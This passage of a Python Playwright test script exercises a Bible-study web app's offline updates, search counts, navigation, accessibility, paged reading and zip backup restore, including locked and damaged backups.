 p.goto(URL);p.wait_for_function("navigator.serviceWorker.controller&&window.__vbApp&&__vbApp.state.notesReady===true");p.wait_for_function("(async()=>{const n=(await caches.keys()).find(x=>x.includes('verbo-v3-shell'));return !!n&&!!(await (await caches.open(n)).match('./app.js'))})()")
 # a window from before erasing existed: nothing is touched until it is closed
 p.evaluate("localStorage.setItem('verbo-me','{}')");q=c.new_page();q.add_init_script('window.__vbGone=1');q.goto(URL);q.wait_for_function("window.__vbApp&&__vbApp.state.notesReady===true");p.evaluate('__vbApp.erRun()');p.get_by_role('heading',name='Close your other Verbo windows').wait_for();assert p.evaluate("localStorage.getItem('verbo-me')")=='{}' and p.evaluate("localStorage.getItem('vb-gone')") is None;q.close();p.get_by_role('button',name='Try again').click();p.get_by_role('heading',name='Verbo is erased').wait_for();assert p.evaluate("localStorage.getItem('verbo-me')") is None
 print('Erase Verbo: only this version, with a second window open',flush=True);c.close()
 # An update that comes while the site is only half updated is not kept: the version that works stays. A phone that holds a mixed copy mends itself
 now=re.search(r"APP_V = '(\d+)'",(ROOT/'app.js').read_text(encoding='utf-8'))[1];nx=str(int(now)+1);page=lambda x:x.replace('js?v='+now,'js?v='+nx);work=lambda x:x.replace('v3-proto-'+now+'-','v3-proto-'+nx+'-');code=lambda x:x.replace("APP_V = '"+now+"'","APP_V = '"+nx+"'")
 SH="caches.keys().then(k=>k.filter(x=>/shell/.test(x)).map(x=>x.replace(/.*proto-(\\d+).*/,'$1')).join())";UP="window.__vbApp&&__vbApp.state.notesReady===true&&navigator.serviceWorker.controller"
 def visitor():
  c=b.new_context(viewport={'width':390,'height':844});p=c.new_page();p.set_default_timeout(60000);p.goto(URL);p.wait_for_function(UP);p.wait_for_function("(async()=>{const k=(await caches.keys()).find(x=>/shell/.test(x)),s=k&&await caches.open(k);return !!(s&&await s.match('./app.js'))})()");return c,p
 look="navigator.serviceWorker.getRegistration().then(r=>r.update().then(()=>1,()=>0)).then(async()=>{let r;for(let i=0;i<150;i++){await new Promise(q=>setTimeout(q,200));r=await navigator.serviceWorker.getRegistration();if(i>3&&!r.installing)break}return [!!r.active,!!r.waiting,!!r.installing]})"
 try:
  for half in ({'sw.js':work},{'sw.js':work,'index.html':page},{'sw.js':work,'app.js':code},{'sw.js':work,'index.html':page,'app.js':code,'support.js':lambda x:x+'\n// other'}):
   # each in a browser of its own: the app looks for updates by itself too, and files of two half updates can make a whole one
   c,p=visitor();SWAP.update(half);assert p.evaluate(look)==[True,False,False],('kept a half update',list(half));p.reload();p.wait_for_function(UP);assert p.evaluate("document.querySelector('script[src*=\"app.js?v=\"]').src.split('=').pop()")==now;c.close();SWAP.clear()
  # whole again: the update comes, and opens
  c,p=visitor();SWAP.update({'sw.js':work,'index.html':page,'app.js':code});p.evaluate(look);p.wait_for_function("navigator.serviceWorker.getRegistration().then(r=>!!r.waiting)");p.evaluate("navigator.serviceWorker.getRegistration().then(r=>r.waiting.postMessage('skipWaiting'))");p.wait_for_function(SH+".then(x=>x==='"+nx+"')");p.goto(URL);p.wait_for_function(UP+"&&/="+nx+"$/.test(document.querySelector('script[src*=\"app.js?v=\"]').src)")
  # a phone that already keeps a mixed copy: it throws it away by itself and opens, and what is written stays
  p.evaluate("""async old=>{localStorage.setItem('verbo-qa','keep');const k=(await caches.keys()).find(x=>/shell/.test(x)),s=await caches.open(k),t=await (await s.match('./app.js')).text();await s.put('./app.js',new Response(t.replace(/APP_V = '\\d+'/,"APP_V = '"+old+"'"),{headers:{'Content-Type':'text/javascript'}}))}""",now);p.goto(URL,wait_until='domcontentloaded');p.wait_for_function(UP,timeout=60000);assert p.locator('#vb-mixed').count()==0 and p.evaluate("localStorage.getItem('verbo-qa')")=='keep'
 finally: SWAP.clear()
 c.close();print('A half update is never kept; a mixed copy mends itself',flush=True)
 # Speed: the lists of Notes and marks are only worked out while that page is open, and are all there then; the saved copy of the app is whole and of this version
 c,p=init(b);p.evaluate("""()=>{const t=Date.now();__vbApp.setState({stack:[],overlay:null,tab:'home',notes:Array.from({length:120},(_,i)=>({id:'sp'+i,kind:i%3?'note':'dev',title:'Speed '+i,body:'b',html:'<p>b</p>',tags:i%4?[]:['Hope'],createdAt:t-i*1e5,updatedAt:t-i*1e5,ref:'John 3:1',book:'John'})),tagList:['Hope']})}""");p.wait_for_timeout(500)
 L="(()=>{const R=__vbApp.renderVals();return [R.noteGroups.length,R.ntItems.length,R.vbgScenes.length]})()";assert p.evaluate(L)==[0,0,0]
 p.evaluate("__vbApp.setState({tab:'library',libMarks:true,ntKind:'all',noteGroup:'all'})");p.locator('.ntks').wait_for();p.locator('.ntcard',has_text='Speed 1').first.wait_for();assert p.evaluate("__vbApp.renderVals().ntItems.filter(x=>x.kind==='nt').length")==120
 p.evaluate("__vbApp.setState({ntTag:'t:hope'})");p.wait_for_timeout(300);assert p.evaluate("__vbApp.renderVals().ntItems.length")==30;p.locator('.ntcard',has_text='Speed 4').first.click();p.locator('.ned-title').wait_for();assert p.locator('.ned-title').input_value().startswith('Speed ')
 p.evaluate("__vbApp.setState({stack:[],tab:'home',libMarks:false,overlay:'votdbg'})");p.wait_for_timeout(400);assert p.evaluate("__vbApp.renderVals().vbgScenes.every(x=>/^data:image/.test(x.url))");c.close()
 c=b.new_context();p=c.new_page();p.set_default_timeout(60000);p.goto(URL);p.wait_for_function("navigator.serviceWorker.controller")
 assert p.evaluate("""async()=>{const k=(await caches.keys()).find(x=>x.includes('verbo-v3-shell')),s=await caches.open(k),t=async u=>{const r=await s.match(u);return r?await r.text():''},[a,b,j,q]=await Promise.all(['./','./index.html','./app.js','./support.js'].map(t)),v=/app\\.js\\?v=(\\d+)/.exec(b)[1];return a===b&&a.length>1e5&&j.includes("APP_V = '"+v+"'")&&q.length>1e5}""");c.close();print('Speed: lists only where they show, a whole saved copy',flush=True)
 # an older copy of the page that gets newer code is fetched and loaded again; when that doesn't help, nothing starts and Try again does the rest
 c=b.new_context(viewport={'width':390,'height':844},service_workers='block');p=c.new_page();p.set_default_timeout(40000);n=[];bad=[1]
 def old(r):
  n.append(1);x=r.fetch();r.fulfill(response=x,body=re.sub(r'app\.js\?v=\d+','app.js?v=1',x.text()) if len(n)<=bad[0] else x.text())
 MIX="window.__vbApp&&__vbApp.state.notesReady===true&&!/v=1$/.test(document.querySelector('script[src*=\"app.js?v=\"]').src)"
 p.route(lambda u:u.split('?')[0]==URL,old);p.goto(URL);p.wait_for_function(MIX);p.wait_for_timeout(1500);assert len(n)==3 and p.locator('#vb-mixed').count()==0,n
 p.evaluate("sessionStorage.removeItem('vb-mix')");n.clear();bad[0]=99;p.goto(URL);G=p.get_by_role('button',name='Try again');G.wait_for();p.get_by_role('heading',name='Verbo is being updated').wait_for();k=len(n);p.wait_for_timeout(2500);assert len(n)==k and p.evaluate("!window.__vbApp&&document.body.inert"),n;bad[0]=0;G.click();p.wait_for_function(MIX);assert p.locator('#vb-mixed').count()==0;c.close();print('An older page loads itself again, or waits',flush=True)
 # == part 2
 # Counts are the real ones and a list that is cut short says so: a Greek or Hebrew number by book, its uses, People and Headings, a word's verses, David's verses; nothing is left over from the last word
 c,p=init(b);p.get_by_role('button',name='Search',exact=True).last.click();q=p.locator('input:visible').first;taps=iter(range(1,60))
 chip=lambda t:p.locator('.srtop .chip:visible').filter(has_text=re.compile('^'+t));tap=lambda t:(p.clock.set_fixed_time(FIXED_DATE.replace(minute=next(taps))),chip(t).click());note=p.locator('.gsnote')
 q.fill('H430');q.press('Enter');chip('Bible 2,248$').wait_for();p.locator('.xrow').get_by_text('2,603 uses').wait_for();tap('Bible');note.get_by_text('Showing the first 200 of 2,248 verses.').wait_for()
 p.get_by_role('button',name=re.compile('^Books:')).click();rows=p.locator('.gsmw:visible');rows.first.wait_for();n=[re.sub(r'\s+',' ',x) for x in rows.all_inner_texts()]
 assert n[0]=='All books 2,248' and len(n)>4 and sum(int(re.sub(r'\D','',x)) for x in n[1:])==2248,n
 rows.filter(has_text='Law').locator('.gsmr').click();note.get_by_text(re.compile(r'first 200 of \d{3} verses')).wait_for();tap('All$')
 q.fill('son');q.press('Enter');chip('People 732$').wait_for(timeout=20000)
 for t in ('Places 85$','Headings 114$'): chip(t).wait_for()
 tap('Headings');note.get_by_text('Showing the first 60 of 114.').wait_for();q.fill('zebra');assert not p.locator('.srtop .chip:visible',has_text='1,780').count()
 q.fill('David');q.press('Enter');tap('All$');p.locator('.gsbest').get_by_role('button',name=re.compile('^Open profile')).click();p.locator('.pgtab',has_text='Verses').click();m=p.locator('.pgmore',has_text='Show more');m.get_by_text('856 left').click();m.get_by_text('596 left').wait_for()
 c.close();print('Counts are true, by book too, and short lists say so',flush=True)
 # Home, Study, notes and entries: Continue keeps the exact place, Back closes what is on top and never loses a drawing, exports keep their paragraphs, and entries are about their own subject.
 c,p=init(b,fresh=True);p.locator('.hqall').first.click();more=p.get_by_role('dialog',name=re.compile('^12 People in John 1'));more.wait_for();p.go_back();more.wait_for(state='hidden');assert p.locator('.hqx .hqc').is_visible(),'Back from the list left Home'
 p.locator('.hqall').first.click();more.wait_for();p.keyboard.press('Escape');more.wait_for(state='hidden');c.close()
 c,p=init(b);at="()=>{const s=document.querySelector('.rscroll'),t=s.getBoundingClientRect().top+60,e=[...s.querySelectorAll('.verse[data-v]')].find(x=>x.getBoundingClientRect().bottom>t);return [e.dataset.v,Math.round(e.getBoundingClientRect().top)]}"
 go=lambda:(p.locator('.hqc').get_by_role('button',name='Continue',exact=True).click(),p.locator('.rtop').wait_for(),p.wait_for_timeout(1700));go()
 p.mouse.move(195,400);p.mouse.wheel(0,1100);p.wait_for_timeout(1500);was=None
 for _ in range(3):
  p.go_back();p.locator('.hqc').wait_for();p.wait_for_timeout(500);go();now=p.evaluate(at);assert was is None or now==was,('Continue lost the place',was,now);was=now
 p.go_back();p.locator('.hqc').wait_for();p.get_by_role('button',name='New',exact=True).last.click();p.locator('.vri',has_text='Note').click();ed=p.locator('.ned[contenteditable=true]');ed.wait_for();p.wait_for_timeout(500);ed.click()
 p.keyboard.type('Alpha');p.keyboard.press('Enter');p.keyboard.type('Omega')
 p.get_by_role('button',name=re.compile('^Template: ')).click();s=p.get_by_role('dialog',name='Templates');s.wait_for();p.go_back();s.wait_for(state='hidden');assert ed.is_visible(),'Back from Templates left the note'
 p.get_by_role('button',name='Draw or write by hand').click();d=p.get_by_role('dialog',name='Drawing');d.wait_for();p.wait_for_timeout(400);p.mouse.move(100,300);p.mouse.down();p.mouse.move(200,360,steps=8);p.mouse.up();p.go_back();d.wait_for(state='hidden');p.locator('.ned figure.ndraw').wait_for()
 p.get_by_role('button',name='More',exact=True).last.click()
 with p.expect_download() as f: p.get_by_role('menuitem',name='Export as Markdown').click()
 md=Path(f.value.path()).read_text();assert 'Alpha\n\nOmega\n\n[Drawing]' in md,md
 p.go_back();p.locator('.hqx .hqc').wait_for();c.close()
 c,p=init(b);p.get_by_role('button',name='Library',exact=True).last.click();p.get_by_role('button',name=re.compile('^People and places')).last.click();find=lambda w:p.locator('.page:visible input').last.fill(w);dr=p.locator('.sheet[role=dialog]:visible')
 find('Paul');p.locator('.tpaz:visible').filter(has_text=re.compile('^P?Paul')).first.click();dr.get_by_text(re.compile('^Saul .q.v.. was born')).wait_for();p.go_back();dr.wait_for(state='hidden')
 p.locator('.page:visible').last.get_by_role('button',name='Places',exact=True).click();find('Abel');p.locator('.tpaz:visible').filter(has_text='short name for Abel').first.click();dr.get_by_text(re.compile('^Town, short name for Abel')).wait_for();dr.get_by_role('button',name='2 Samuel 20:14').wait_for();assert 'Cain' not in dr.inner_text();c.close()
 print('Continue, Back, drawings, Markdown and entries keep to their own',flush=True)
 # Accessibility: a page or the menu takes the keyboard and hides what is behind it, closing gives it back, and small buttons are easy to tap.
 c,p=init(b);on=lambda:p.evaluate("()=>{const e=document.activeElement;return (e.getAttribute('aria-label')||e.innerText||'').trim()}")
 def held(sel,n=8):
  for _ in range(n):
   p.keyboard.press('Tab');assert p.evaluate("s=>{const e=document.activeElement;return e===document.body||!!e.closest(s+',.scrim')}",sel),(sel,'focus went behind',on())
 p.get_by_role('button',name='Open menu').focus();p.keyboard.press('Enter');p.wait_for_function("()=>document.activeElement.matches('.drawer')");held('.drawer',20)
 p.keyboard.press('Escape');p.wait_for_function("()=>document.activeElement.getAttribute('aria-label')==='Open menu'")
 p.get_by_role('navigation',name='Main').last.get_by_role('button',name='Library',exact=True).click();o=p.get_by_role('button',name=re.compile('^People and places')).last;o.focus();p.keyboard.press('Enter')
 p.wait_for_function("()=>document.activeElement.matches('.page')&&document.querySelector('.vb>.scroll').inert");held('.page')
 p.keyboard.press('Escape');p.wait_for_function("()=>/^People and places/.test(document.activeElement.getAttribute('aria-label')||document.activeElement.innerText)")
 assert not p.locator('.vb>.scroll').first.evaluate('e=>e.inert')
 p.get_by_role('button',name=re.compile('^Maps and journeys')).last.click();d=p.locator('.atseg button').first;d.wait_for();p.wait_for_timeout(400)
 assert d.evaluate("e=>{const r=e.getBoundingClientRect();return [r.top-1.5,r.bottom+1.5].every(y=>e.contains(document.elementFromPoint(r.left+r.width/2,y)))}"),'Maps is less than 43px tall to a finger'
 p.keyboard.press('Escape');p.get_by_role('navigation',name='Main').last.wait_for()
 # a verse chosen with the keyboard: its tools are next, and Escape goes back to the verse
 p.get_by_role('navigation',name='Main').last.get_by_role('button',name='Read',exact=True).click();p.locator('.rscroll .verse [role=button]').first.wait_for();p.wait_for_timeout(1500)
 p.evaluate("()=>[...document.querySelectorAll('.rscroll .verse [role=button]')].find(x=>{const r=x.getBoundingClientRect();return r.top>150&&r.top<500}).focus()");p.keyboard.press('Tab');p.keyboard.press('Shift+Tab');v=on();p.keyboard.press('Enter')
 p.wait_for_function("()=>!!document.activeElement.closest('.vbar')");p.keyboard.press('Escape');p.wait_for_function("()=>document.activeElement.matches('.verse [role=button]')");assert on()==v,(on(),v)
 # Escape closes a drawer of a note and leaves the note open
 p.get_by_role('navigation',name='Main').last.get_by_role('button',name=re.compile('^Journal')).click();p.locator('.fab:visible').click();p.locator('.vri').filter(has_text='Note').first.click();d=p.locator('.ned-date');d.wait_for()
 p.wait_for_timeout(700) # a new note takes the focus for its own text first
 d.focus();p.keyboard.press('Enter');p.get_by_role('dialog',name='Note date').wait_for();p.keyboard.press('Escape');p.get_by_role('dialog',name='Note date').wait_for(state='detached');assert d.is_visible();c.close()
 print('Accessibility: focus, Escape and tap areas passed',flush=True)
 # A verse stays on the screen when the chapter before it (here in another book's file) arrives late, also where the browser does not keep the place by itself (iPhone).
 for lay,sel in (('One pane','.rscroll'),('Split','.sptop')):
  c,p=init(b);held=[];p.add_style_tag(content='.rinf{overflow-anchor:none!important}')
  if lay=='Split': p.get_by_role('button',name='Read',exact=True).last.click();p.get_by_role('button',name='Reading options').click();p.locator('button:visible',has_text=re.compile('^Split$')).first.click();p.locator('.sptop .verse').first.wait_for()
  p.route(re.compile('/data/bsb/0[.]json'),lambda r:held.append(r));p.get_by_role('button',name='Search',exact=True).last.click();p.locator('input:visible').first.fill('Exodus 1:15');p.locator('.scroll').get_by_text('midwives').first.wait_for();p.wait_for_timeout(700);p.locator('.scroll button').filter(has_text=re.compile('^Read$')).first.click()
  Y="s=>[...document.querySelectorAll(s+' .verse[data-v=\"15\"]')].filter(e=>!e.closest('.chpv')).map(e=>Math.round(e.getBoundingClientRect().top))[0]"
  p.locator(sel+' .verse[data-v="15"]').first.wait_for();p.wait_for_timeout(900 if lay=='One pane' else 3600);a=p.evaluate(Y,sel);assert held and not p.locator(sel+' .chpv.pv [data-nv]').count()
  [r.continue_() for r in held];p.locator(sel+' .chpv.pv [data-nv]').first.wait_for(state='attached');p.wait_for_timeout(1500);z=p.evaluate(Y,sel);assert 50<z<770 and abs(z-a)<16,(lay,a,z);c.close()
 # A slow file: the verse still opens when the book takes longer than four seconds.
 c,p=init(b);held=[];p.route(re.compile('/data/bsb/43[.]json'),lambda r:held.append(r));p.get_by_role('button',name='Search',exact=True).last.click();p.locator('input:visible').first.fill('Acts 9:35');p.wait_for_timeout(1200);p.locator('.scroll button').filter(has_text=re.compile('^Read$')).first.click();p.locator('.rscroll').wait_for();p.clock.set_fixed_time(FIXED_DATE.replace(second=30));p.wait_for_timeout(300)
 [r.continue_() for r in held];p.locator('.rscroll .verse[data-v="35"]').first.wait_for();p.wait_for_timeout(1200);z=p.evaluate("()=>[...document.querySelectorAll('.rscroll .verse[data-v=\"35\"]')].filter(e=>!e.closest('.chpv')).map(e=>Math.round(e.getBoundingClientRect().top))[0]");assert held and 50<z<770,z;c.close()
 print('An opened verse stays put while slow chapters arrive',flush=True)
 # The Bible turns pages and doesn't scroll (v366): every line of a chapter is whole on one of its pages, the same pages come going back, a swipe up or sideways turns one, and a turned phone or a new text size keeps the verse.
 SEE="""()=>{const sc=document.querySelector('.rscroll,.cmpsc,.sptop'),a=__vbApp,x=a.pgBox(sc),r=sc.getBoundingClientRect(),m=/inset\\(([\\d.]+)px 0px ([\\d.]+)px/.exec(sc._cp),T=r.top+ +m[1],B=r.bottom- +m[2],k=a.state.book+' '+a.state.ch,O=a.pgOf(sc,x.T+6),h0=O.Hs[O.i].getBoundingClientRect().top,nx=O.Hs[O.i+1],h1=nx?nx.getBoundingClientRect().top:1e9,L=a.pgLines(sc,h0-1,h1-1).filter(q=>q.t>=h0-2&&q.t<h1-1).sort((p,q)=>p.t-q.t);
  return {k:O.Hs[O.i].dataset.chh,n:O.n,of:O.M.at.length,all:L.length,see:L.map((q,j)=>[j,q]).filter(([j,q])=>q.t>=T-2&&q.b<=B+2).map(([j])=>j),v:[...sc.querySelectorAll('[data-v]:not([data-i])')].filter(e=>{const q=e.getBoundingClientRect();return q.height&&q.top>=T-2&&q.bottom<=B+2}).map(e=>+e.dataset.v)}}"""
 for st,bk in (({'layout':'single'},('John',3)),({'layout':'compare','ver2':'KJV'},('Esther',8)),({'layout':'split'},('Jude',1))):
  c,p=init(b);p.evaluate("s=>{__vbApp.setState(s);__vbApp.goTab('read')}",st);p.wait_for_timeout(500);p.evaluate("a=>__vbApp.openPassage(...a)",list(bk));p.wait_for_function("k=>__vbApp.state.book+' '+__vbApp.state.ch===k&&document.querySelector('.rinf')._cp",arg=bk[0]+' '+str(bk[1]));p.wait_for_timeout(2500);fw=[];got=set();q=p.evaluate(SEE);k0=q['k']
  while q['k']==k0 and len(fw)<30: fw.append(q['n']);got|=set(q['see']);al=q['all'];p.keyboard.press('ArrowRight');p.wait_for_timeout(700);q=p.evaluate(SEE)
  assert got==set(range(al)) and fw==list(range(len(fw))) and len(fw)>1,(st,bk,'lines never whole on a page',sorted(set(range(al))-got)[:5],fw);bw=[]
  for _ in fw: p.keyboard.press('ArrowLeft');p.wait_for_timeout(700);q=p.evaluate(SEE);bw.append((q['k'],q['n']))
  assert bw==[(k0,n) for n in fw[::-1]],(st,'other pages going back',fw,bw);c.close()
 c,p=init(b);p.evaluate("__vbApp.openPassage('John',3)");p.wait_for_function("document.querySelector('.rscroll')&&document.querySelector('.rscroll')._cp");p.wait_for_timeout(2500);pn=lambda:p.evaluate(SEE)['n'];assert pn()==0 and re.match('1 of [0-9]+$',p.locator('.pgn').inner_text())
 p.mouse.move(195,400);p.mouse.wheel(0,120);p.wait_for_timeout(1200);assert pn()==1,('one turn of the wheel is one page',pn());p.keyboard.press('ArrowRight');p.wait_for_timeout(900);q=p.evaluate(SEE);v=q['v'][1]
 p.set_viewport_size({'width':700,'height':600});p.wait_for_timeout(1300);assert v in p.evaluate(SEE)['v'],(v,p.evaluate(SEE));p.set_viewport_size({'width':390,'height':844});p.wait_for_timeout(1300);assert p.evaluate(SEE)['v']==q['v'],(q,p.evaluate(SEE))
 for _ in range(12): p.keyboard.press('Tab')
 assert p.evaluate("__vbApp.state.book+' '+__vbApp.state.ch")=='John 3','Tab left the chapter';c.close()
 print('The Bible turns pages: every line whole, the same pages going back, the place kept',flush=True)
 # The Library and Offline and backup show the same dictionaries, in the same order, and none has the Bible's cover.
 c,p=init(b);p.get_by_role('button',name='Library',exact=True).last.click();p.locator('.libpin button',has_text='Dictionaries').dispatch_event('click');p.locator('[data-fid="dbt"]').wait_for()
 lib=p.locator('[data-fid] .vti').all_inner_texts();assert len(lib)==6 and 'Bible' not in p.locator('[data-fid] .vlb').all_inner_texts(),lib
 p.locator('[data-fid="dbt"] button:not([tabindex="-1"])').last.click();p.get_by_role('dialog').get_by_role('button',name=re.compile('^Open')).first.click();p.get_by_text('Who he is and what he did').wait_for();c.close()
 c,p=init(b);p.get_by_role('button',name='Open menu').last.click();p.get_by_role('button',name=re.compile('^Offline and backup')).last.click();p.get_by_text('Dictionary of Bible Themes').wait_for();t=p.locator('.page:visible').last.inner_text();t=t[t.index('Dictionaries'):t.index('Tools')]
 assert [x for x in t.split('\n') if x in lib]==lib,(lib,t);c.close()
 print('Library and offline lists agree',flush=True)
 # == part 3
 # With a lot of photos and videos, a backup is a zip read one part at a time: locked or not, damaged, repacked, with or without the files.
 def shut(raw,how):
  z=zipfile.ZipFile(io.BytesIO(raw));o=io.BytesIO();q=zipfile.ZipFile(o,'w',zipfile.ZIP_DEFLATED,compresslevel=1)
  for n in z.namelist():q.writestr('verbo-backup/'+n,z.read(n))
  q.writestr('__MACOSX/verbo-backup/._backup.json','x');q.close();return o.getvalue()
 BIG="""async()=>{const d=await new Promise(r=>{const q=indexedDB.open('verbo-lib',2);q.onsuccess=()=>r(q.result)}),a=new Uint8Array(27*1048576);for(let i=0;i<a.length;i+=4)a[i]=i>>9;
  await new Promise((ok,no)=>{const t=d.transaction(['files','works','meta'],'readwrite');t.objectStore('files').put(new File([a],'my film.mp4',{type:'video/mp4'}),'vdqa1');t.objectStore('works').put({title:'QA zip book',secs:[{title:'One',parts:['<p>Grace and peace</p>'],txt:'Grace and peace'}]},'uzip1');
   t.objectStore('meta').put([{id:'uzip1',user:true,work:true,title:'QA zip book',type:'Books',tag:'EPUB',at:1}],'libUser');t.objectStore('meta').put([{id:'nzip1',title:'QA zip note',html:'<p>Kept safe</p>',createdAt:1,updatedAt:1}],'notes');t.oncomplete=ok;t.onabort=()=>no(t.error)});d.close();
  localStorage.setItem('verbo-videos',JSON.stringify([{id:'vdqa1',k:'file',t:'My film',sz:a.length,at:1}]))}"""
 HAVE="""async()=>{const d=await new Promise(r=>{const q=indexedDB.open('verbo-lib',2);q.onsuccess=()=>r(q.result)}),g=(s,m,k)=>new Promise(r=>{const q=d.transaction(s).objectStore(s)[m](k);q.onsuccess=()=>r(q.result)});const ids=(await g('files','getAllKeys')).filter(k=>k.startsWith('vdqa')),b=ids.length?await g('files','get',ids[0]):null;let ok=null;if(b){const a=new Uint8Array(await b.arrayBuffer());ok=b.type+' '+a.length;for(let i=0;i<a.length;i+=4)if(a[i]!==((i>>9)&255)){ok='wrong at '+i;break}}
  const w=await g('works','get','uzip1'),n=(await g('meta','get','notes'))||[];d.close();return [ids.length,ok,!!w&&w.secs[0].txt,n.filter(x=>x.id==='nzip1').length]}"""
 FULL=[1,'video/mp4 28311552','Grace and peace',1]
 def backups(p): p.get_by_role('button',name='Open menu').click();p.get_by_role('button',name='Offline and backup').click();p.get_by_role('button',name='Restore',exact=True).wait_for()
 def saved(p):
  with p.expect_download(timeout=60000) as d: p.get_by_role('button',name='Save a backup',exact=True).click()
  assert re.match(r'verbo-backup-(locked-)?[0-9-]+[.]zip$',d.value.suggested_filename),d.value.suggested_filename;return Path(d.value.path()).read_bytes()
 def give(p,raw,name='b.zip'): p.locator('#vb-in-restore').set_input_files({'name':name,'mimeType':'application/zip','buffer':raw})
 def restored(p): p.get_by_role('dialog').filter(has_text='Backup restored').wait_for(timeout=60000)
 c,p=init(b);p.evaluate(BIG);reloadhome(p);backups(p);plain=saved(p);z=zipfile.ZipFile(io.BytesIO(plain));assert z.testzip() is None and sorted(z.namelist())==['backup.json','books/uzip1.json','files/vdqa1-my_film.mp4'],z.namelist()
 p.get_by_role('button',name=re.compile('^Backups are not locked')).first.click();p.locator('#vb-enc-1').fill('grace and peace to you');p.locator('#vb-enc-2').fill('grace and peace to you');p.get_by_role('dialog',name='Protect your backups').locator('.pill.pri').click();d=p.get_by_role('dialog',name='Save your recovery key');d.get_by_role('checkbox').check(timeout=30000);d.locator('.pill.pri').click();p.get_by_text('Backups are now locked').first.wait_for()
 locked=saved(p);z=zipfile.ZipFile(io.BytesIO(locked));assert sorted(z.namelist())==['index','lock.json','part-1','part-2'] and b'QA zip' not in locked and b'my_film' not in locked;c.close()
 for name,raw in (('plain',plain),('repacked',shut(plain,1))):
  c,p=init(b,fresh=True);p.on('dialog',lambda d:d.accept());backups(p);give(p,raw);restored(p);assert p.evaluate(HAVE)==FULL,(name,p.evaluate(HAVE))
  if name=='plain': p.get_by_role('button',name='Done',exact=True).click();p.goto(URL);p.locator('.hqc').wait_for();backups(p);give(p,raw);restored(p);assert p.evaluate(HAVE)==FULL # a second time adds nothing twice
  c.close()
 c,p=init(b,fresh=True);p.on('dialog',lambda d:d.accept());backups(p)
 give(p,plain[:len(plain)//2]);p.get_by_text('This backup is damaged, or it didn\u2019t finish downloading').wait_for();assert p.evaluate(HAVE)==[0,None,False,0]
 give(p,shut(epub(),1).replace(b'backup.json',b'backup.txtt'));p.get_by_text('This file isn\u2019t a Verbo backup').wait_for()
 give(p,locked);p.locator('#vb-enc-open').fill('not the passphrase');p.get_by_role('dialog',name='This backup is locked').locator('.pill.pri').click();p.get_by_text('That passphrase doesn\u2019t open this backup').wait_for();p.locator('#vb-enc-open').fill('grace and peace to you');p.get_by_role('dialog',name='This backup is locked').locator('.pill.pri').click();restored(p);assert p.evaluate(HAVE)==FULL,p.evaluate(HAVE);c.close()
 # Notes first, files later: every note ends with the backup's own picture and drawing, what is on this phone stays, and doing it again adds nothing.
 def two(kind,mine,at='2026-12-01T00:00:00.000Z'):
  nt=[{'id':'nl1','title':'QA link','html':'<p>Hi</p><figure data-file="flk1"></figure><figure data-file="flk2"></figure>','body':'Hi','createdAt':5,'updatedAt':5}];im=b'BACKUP PIC'
  j={'app':'verbo','kind':'backup','v':1,'at':at,'meta':{'notes':nt},'local':{},'works':{},'draws':{'flk2':[{'t':'pen','c':'ink','w':2,'p':[[1,1],[9,9]]}]},'files':{'flk1':{'type':'image/png','name':'p.png','size':len(im),'data':'data:image/png;base64,'+base64.b64encode(im).decode()}}};raw=json.dumps(j).encode()
  if kind=='zip': del j['files']['flk1']['data'];j['files']['flk1']['path']='files/flk1-p.png';j['v']=2;o=io.BytesIO();q=zipfile.ZipFile(o,'w');q.writestr('backup.json',json.dumps(j));q.writestr('files/flk1-p.png',im);q.close();raw=o.getvalue()
  LK="""async()=>{const d=await new Promise(r=>{const q=indexedDB.open('verbo-lib',2);q.onsuccess=()=>r(q.result)}),g=(s,m,k)=>new Promise(r=>{const q=d.transaction(s).objectStore(s)[m](k);q.onsuccess=()=>r(q.result)}),n=(await g('meta','get','notes')).find(x=>x.id==='nl1'),o=[];for(const [,k] of n.html.matchAll(/data-file="([^"]+)"/g)){const f=await g('files','get',k);o.push(!f?null:f instanceof Blob?await f.text():JSON.stringify(f.strokes).length)}
   const a=await g('files','get','flk1'),c=(await g('files','getAllKeys')).filter(k=>/^flk/.test(k)).length;d.close();return [o,a&&await a.text(),c]}"""
  c,p=init(b,fresh=True);p.on('dialog',lambda d:d.accept())
  if mine: p.evaluate("""async m=>{const d=await new Promise(r=>{const q=indexedDB.open('verbo-lib',2);q.onsuccess=()=>r(q.result)});await new Promise(r=>{const t=d.transaction('files','readwrite'),o=t.objectStore('files');o.put(new File([m],'p.png',{type:'image/png'}),'flk1');o.put({strokes:[{t:'marker',c:'red',w:9,p:[[2,2],[3,3],[4,4],[5,5]]}]},'flk2');t.oncomplete=r});d.close()}""",mine)
  out=[]
  for step in ('light','full','full'):
   backups(p)
   if step=='light': p.evaluate("()=>{const put=IDBObjectStore.prototype.put;IDBObjectStore.prototype.put=function(v,k){if(v instanceof Blob)throw new DOMException('no space','QuotaExceededError');return put.call(this,v,k)}}")
   give(p,raw,'b.zip' if kind=='zip' else 'b.json')
   if step=='light' and mine!='BACKUP PIC': p.get_by_role('button',name='Restore without them').click()
   restored(p);out.append(p.evaluate(LK));p.get_by_role('button',name='Done',exact=True).click();p.goto(URL);p.locator('.hqx .hqc').wait_for()
  c.close();return out
 for kind in ('json','zip'):
  for mine,n in (('PHONE PIC',4),('OTHER PIC!',4),('BACKUP PIC',3),(None,2)):
   r=two(kind,mine);assert r[1]==r[2] and r[1][0][0]=='BACKUP PIC' and r[1][0][1] and r[1][1]==(mine or 'BACKUP PIC') and r[1][2]==n,(kind,mine,r)
   assert r[0][0][0] in (None,'BACKUP PIC'),(kind,mine,r)
 print('Notes first, files later: every note finds its own picture',flush=True)
 # The question before a restore: it says what is inside before any part is read, closing it changes nothing, and Notes only brings the notes.
 c,p=init(b,fresh=True);p.on('dialog',lambda d:d.accept());asks=[];p.evaluate("()=>{window.__qaPick=null;const s=Blob.prototype.stream;window.__read=0;const a=Blob.prototype.arrayBuffer;Blob.prototype.arrayBuffer=function(){window.__read+=this.size;return a.call(this)}}")
 backups(p);give(p,plain);d=p.get_by_role('dialog',name='Restore this backup?');d.get_by_text('1 video and 1 book').wait_for();d.get_by_text('1 note',exact=True).wait_for();d.get_by_text('27 MB').wait_for();assert p.evaluate('window.__read')<2000000,p.evaluate('window.__read')
 d.get_by_role('button',name='Close').click();d.wait_for(state='hidden');p.wait_for_timeout(1500);assert p.evaluate(HAVE)==[0,None,False,0]
 give(p,plain);d.wait_for();p.keyboard.press('Escape');d.wait_for(state='hidden');p.wait_for_timeout(1000);assert p.evaluate(HAVE)==[0,None,False,0]
